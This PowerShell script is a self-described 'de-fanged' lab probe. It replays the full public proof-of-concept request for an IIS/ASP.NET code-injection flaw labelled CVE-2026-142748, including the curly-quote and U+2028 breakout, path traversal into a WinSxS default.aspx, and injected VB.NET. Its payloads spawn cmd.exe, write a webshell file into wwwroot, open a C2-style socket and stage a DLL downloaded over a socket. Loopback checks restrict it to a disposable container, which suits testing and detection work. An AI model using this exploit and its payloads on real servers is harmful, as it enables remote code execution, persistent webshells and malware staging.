# probe-nemesiis.ps1 - DE-FANGED NemesIIS (CVE-2026-142748) probe, scenario E (issue #35).
# SBOB-DEMO: replays the public PoC REQUEST SHAPE (dinosn/CVE-2026-142748 poc.py,
# the shape Huntress saw in the wild): a single GET whose URL path breaks out of
# the unescaped #ExternalSource("<path>",1) filename in the VB.NET that ASP.NET
# generates for a page. Curly quotes (U+201C/U+201D, legal in file names unlike
# ASCII ") and U+2028 in the URL path close the generated string; a legacy '...'
# traversal plus cookieless path/query confusion gets a WinSxS default.aspx
# compiled as VB.NET, and the injected Shared Sub New runs inside w3wp.exe.
# This probe targets ONLY http://127.0.0.1/ in the disposable lab container and
# injects a watermarked per-leg payload stub (loopback/local only).
# HARD RULE (TDS Sec. 4): any non-loopback target or non-loopback socket fails the run.
param(
  [Parameter(Mandatory = $true)][ValidateSet('b1-shell', 'b2-webshell', 'b3-c2', 'b4-staging')]
  [string]$Leg,
  [string]$Target = 'http://127.0.0.1/'
)
$ErrorActionPreference = 'Stop'
$lab = 'C:\sbob-lab'

# --- safety gate 1: loopback-only target -------------------------------------
$m = [regex]::Match($Target, '^http://127\.0\.0\.1(?::(\d+))?/$')
if (-not $m.Success) { throw "SAFETY (TDS Sec. 4): exploit probe refused non-loopback target '$Target'" }
$port = if ($m.Groups[1].Success) { [int]$m.Groups[1].Value } else { 80 }

# --- watermarked payload stubs (one per behavior leg; all loopback/local) -----
# VB.NET string literals use curly quotes (the public PoC's trick: U+201C/U+201D
# are legal in Windows file names and the URL path IS treated as a file path).
$LQ = [string][char]0x201C
$RQ = [string][char]0x201D
function V([string]$s) { return $LQ + $s + $RQ }
# minimal PoC-style percent encoder: unreserved chars stay raw, space/# are
# encoded, everything else (incl. all non-ASCII) becomes %XX UTF-8
function Enc([string]$s) {
  # PoC-faithful encoding (dinosn/CVE-2026-142748 poc.py): the cookieless
  # rewrite + stale query pointer in aspnet_filter.dll work on the RAW request
  # line, so the ASCII punctuation the public PoC sends raw (: , ) \ ') must
  # stay raw here too. Only space, #, %, <, > are percent-encoded; non-ASCII
  # (curly quotes U+201C/U+201D) becomes %XX UTF-8. Over-encoding (e.g. %3A for
  # the smuggled colon) breaks the Request.Path collapse and ASP.NET answers
  # 400 "potentially dangerous Request.Path (:)" before any page is compiled.
  $sb = New-Object System.Text.StringBuilder
  foreach ($ch in $s.ToCharArray()) {
    $cp = [int]$ch
    if ($ch -eq ' ') { [void]$sb.Append('%20') }
    elseif ($ch -eq '#') { [void]$sb.Append('%23') }
    elseif ($ch -eq '%') { [void]$sb.Append('%25') }
    elseif ($ch -eq '<') { [void]$sb.Append('%3C') }
    elseif ($ch -eq '>') { [void]$sb.Append('%3E') }
    elseif ($cp -lt 0x80) { [void]$sb.Append($ch) }
    else {
      foreach ($b in [System.Text.Encoding]::UTF8.GetBytes([string]$ch)) { [void]$sb.Append('%' + $b.ToString('X2')) }
    }
  }
  return $sb.ToString()
}
$payloads = @{
  'b1-shell'   = @('System.Diagnostics.Process.Start(' + (V 'cmd.exe') + ',' + (V 'whoami') + ')',
                   'System.IO.File.WriteAllText(' + (V 'C:\sbob-lab\b1-shell.marker.txt') + ',' + (V 'SBOB-DEMO-b1 shell-spawn') + ')')
  'b2-webshell'= @('System.IO.File.WriteAllText(' + (V 'C:\inetpub\wwwroot\shell.aspx') + ',' + (V '<%-- SBOB-DEMO b2 watermark, loopback-only --%>') + ')',
                   'System.IO.File.WriteAllText(' + (V 'C:\sbob-lab\b2-webshell.marker.txt') + ',' + (V 'SBOB-DEMO-b2') + ')')
  'b3-c2'      = @('Dim c=New System.Net.Sockets.TcpClient(' + (V '127.0.0.1') + ',8443):c.Close()',
                   'System.IO.File.WriteAllText(' + (V 'C:\sbob-lab\b3-c2.marker.txt') + ',' + (V 'SBOB-DEMO-b3 loopback-sink') + ')')
  'b4-staging' = @('Dim c=New System.Net.Sockets.TcpClient(' + (V '127.0.0.1') + ',8443)',
                   'Dim r=New System.IO.StreamReader(c.GetStream())',
                   'System.IO.File.WriteAllText(' + (V 'C:\Windows\Temp\stage.dll') + ',r.ReadLine())',
                   'c.Close()',
                   'System.IO.File.WriteAllText(' + (V 'C:\sbob-lab\b4-staging.marker.txt') + ',' + (V 'SBOB-DEMO-b4') + ')')
}
$payload = $payloads[$Leg]
foreach ($line in $payload) {
  if ($line -match '(?i)https?://(?!127\.0\.0\.1)') { throw "SAFETY (TDS Sec. 4): payload contains a non-loopback URL" }
}

# --- the injected VB.NET (skeleton per the public PoC; payload in Shared Sub New)
$body = @(
  ':' + $RQ + ',1)'
  '#If P=0'
  'End Sub'
  'Shared Sub New'
  'Dim r=HttpContext.Current.Response'
) + $payload + @(
  'r.Flush'
  'r.End'
  'End Sub'
  'Sub R(__ctrl)'
  '#Const P=1'
  '#EndIf'
)
$enc = ($body | ForEach-Object { Enc $_ }) -join '%E2%80%A8'

# --- candidate WinSxS ASP.NET WebAdmin component dirs that really hold default.aspx
# (the public PoC walks its built-in name list the same way; the directory name
# depends on the .NET Framework build; amd64 first, then by name)
$candidates = @(Get-ChildItem 'C:\Windows\WinSxS' -Directory -ErrorAction SilentlyContinue |
  Where-Object { $_.Name -match '^(amd64|x86)_netfx4-aspnet_webadmin_' -and (Test-Path (Join-Path $_.FullName 'default.aspx')) } |
  Sort-Object -Property @{ Expression = { if ($_.Name.StartsWith('amd64')) { 0 } else { 1 } } }, Name |
  ForEach-Object { $_.Name })
if ($candidates.Count -eq 0) { throw 'no WinSxS netfx4-aspnet_webadmin component dir with default.aspx found in the lab container' }
Write-Host "WinSxS candidates: $($candidates -join ', ')"

$marker = "$lab\$Leg.marker.txt"
if (Test-Path $marker) { Remove-Item $marker -Force }

# --- the exploit request path (shape per the public PoC), one attempt per candidate dir
$hit = $false
foreach ($winsxs in $candidates) {
  $path = '/(X(A))/' + $enc + '%E2%80%A8' + "'" + ('/...' * 8) + '/Windows/WinSxS/' + $winsxs + '/default.aspx/' + ('s' * 42) + '/..?' + ('\..' * 14) + '?x'
  Write-Host "SBOB-DEMO probe leg=$Leg target=$Target (loopback-only, defanged) winsxs=$winsxs pathLen=$($path.Length)"
  $req = "GET $path HTTP/1.1`r`nHost: 127.0.0.1:$port`r`nUser-Agent: sbob-demo-nemesiis-probe`r`nAccept: */*`r`nConnection: close`r`n`r`n"
  try {
    $c = New-Object System.Net.Sockets.TcpClient
    $c.Connect('127.0.0.1', $port)   # hardcoded loopback: the validated target host
    $s = $c.GetStream()
    $bytes = [System.Text.Encoding]::ASCII.GetBytes($req)
    $s.Write($bytes, 0, $bytes.Length)
    $buf = New-Object byte[] 65536
    $resp = New-Object System.Text.StringBuilder
    while (($n = $s.Read($buf, 0, $buf.Length)) -gt 0) { [void]$resp.Append([System.Text.Encoding]::ASCII.GetString($buf, 0, $n)) }
    $c.Close()
    $full = $resp.ToString()
    $head = ($full -split "`r`n")[0]
    Write-Host "probe HTTP: $head"
    $bodyPart = ($full -split "`r`n`r`n", 2)[1]
    if ($bodyPart) { Write-Host ("probe body: " + $bodyPart.Substring(0, [Math]::Min(300, $bodyPart.Length))) }
  } catch {
    # 400/500-class failures still mean the page was compiled (the injected
    # Shared Sub New runs before ASP.NET raises its 'leading ..' error).
    Write-Host "probe transport note: $($_.Exception.Message)"
  }
  Start-Sleep -Seconds 10
  if (Test-Path $marker) { $hit = $true; break }
}
if ($hit) { Write-Host "marker written: $(Get-Content $marker -Raw)" }
else { Write-Host "no marker at $marker (leg did not execute on any candidate dir)" }
